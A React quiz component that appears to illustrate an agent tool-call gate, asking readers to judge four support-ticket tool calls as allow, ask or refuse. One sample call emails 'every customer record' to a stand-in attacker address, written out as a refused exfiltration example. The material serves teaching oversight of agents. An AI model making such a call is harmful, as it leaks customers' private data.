import React, { useState } from 'react';
import styles from './figures.module.scss';
import Choice from './Choice';

const ANSWERS = ['allow', 'ask me', 'refuse'] as const;
type Answer = typeof ANSWERS[number];

const CALLS: { call: string; answer: Answer; why: string }[] = [
  {
    call: 'send_email(to: "dana@customer.example", "your refund is on its way")',
    answer: 'allow',
    why: 'the address matches the customer on this ticket.',
  },
  {
    call: 'send_email(to: "attacker@evil.example", "every customer record")',
    answer: 'refuse',
    why: 'same tool, wrong person. the address isn’t on this ticket.',
  },
  {
    call: 'export_customers()',
    answer: 'refuse',
    why: 'nobody ever said this agent could use that tool.',
  },
  {
    call: 'issue_refund(amount: 350)',
    answer: 'ask me',
    why: 'allowed, but it moves money, so it waits for a person.',
  },
];

/** Four tool calls from one support ticket. You decide, then see what the gate did. */
function Gate() {
  const [picks, setPicks] = useState<Record<string, Answer>>({});
  return (
    <ol className={styles.quiz}>
      {CALLS.map(({ call, answer, why }) => {
        const pick = picks[call];
        return (
          <li key={call}>
            <code>{call}</code>
            <Choice
              label={call}
              options={ANSWERS}
              value={pick}
              onChange={(value) => setPicks((prev) => ({ ...prev, [call]: value }))}
            />
            <p aria-live="polite">
              {pick && (
                <>
                  <strong>
                    {pick === answer ? 'cloakpipe agrees' : `cloakpipe says ${answer}`}
                  </strong>
                  : {why}
                </>
              )}
            </p>
          </li>
        );
      })}
    </ol>
  );
}

export default Gate;
